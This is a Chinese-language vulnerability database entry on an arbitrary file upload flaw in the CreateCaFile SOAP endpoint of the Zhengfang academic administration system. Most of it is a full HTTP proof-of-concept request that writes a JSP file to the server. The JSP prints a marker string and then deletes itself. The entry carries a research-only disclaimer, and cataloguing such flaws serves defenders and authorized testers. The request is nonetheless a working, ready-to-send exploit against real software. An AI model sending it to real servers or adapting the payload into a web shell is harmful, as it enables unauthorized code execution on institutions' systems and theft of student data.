---
title: 正方教务管理系统 CreateCaFile 任意文件上传漏洞
cve: ''
severity: 高危
type: 文件写入
vendor: ''
product: 正方教务管理系统
published: '2024-11-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/70c8d9b9-cb5f-4002-9bde-5b1f63af06ed
biupoc_url: https://poc.biu.life/ti/cXJTn6rqlDrv-74RQkd4xYzo-i1DffveZq78C7UA_46k3SGqauMRkaEQ6PlVj6Cp428XK1D_qrhfVNcSkuXFeKlPd2tb5RWeklFv0mcrL63UIyRkEVQlsxs
references:
- https://www.secevery.com/toBugInfo?id=1859543499932483585
- https://www.ddpoc.com/DVB-2023-4185.html
---

# 正方教务管理系统 CreateCaFile 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cXJTn6rqlDrv-74RQkd4xYzo-i1DffveZq78C7UA_46k3SGqauMRkaEQ6PlVj6Cp428XK1D_qrhfVNcSkuXFeKlPd2tb5RWeklFv0mcrL63UIyRkEVQlsxs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件写入
- **影响产品**：正方教务管理系统
- **收录日期**：2024-11-21
- **PoC 状态**：Public

## 描述

文件写入漏洞是指攻击者通过某种方式向服务器写入恶意文件，从而可能导致服务器被控制、数据被篡改或删除、服务被中断等严重后果。这种漏洞通常是由于应用程序对用户输入的文件名、路径或内容没有进行严格的验证和过滤，或者对文件上传功能的权限控制不够严格，使得攻击者能够上传恶意脚本或修改服务器上的文件。

## PoC

```http
POST /zfca/axis/CreateCaFile HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 885
Content-Type: text/xml;charset=UTF-8
Soapaction: ""
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.732.74 Safari/537.36

<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:pub="http://pubService.webServices.zfca.zfsoft.com">
   <soapenv:Header/>
   <soapenv:Body>
      <pub:createFile soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
         <filepath xsi:type="soapenc:string" xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/">159357777.jsp</filepath>
         <content xsi:type="soapenc:string" xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/">
<![CDATA[
  <%
 out.println(new String(new sun.misc.BASE64Decoder().decodeBuffer("ZTE2NTQyMTExMGJhMDMwOTlhMWMwMzkzMzczYzViNDM=")));
 new java.io.File(application.getRealPath(request.getServletPath())).delete();
 %>
]]>
</content>
      </pub:createFile>
   </soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2024/2024_正方教务管理系统-createcafile-任意文件上传漏洞.http`](../../pocs/2024/2024_正方教务管理系统-createcafile-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/70c8d9b9-cb5f-4002-9bde-5b1f63af06ed
- https://www.secevery.com/toBugInfo?id=1859543499932483585
- https://www.ddpoc.com/DVB-2023-4185.html
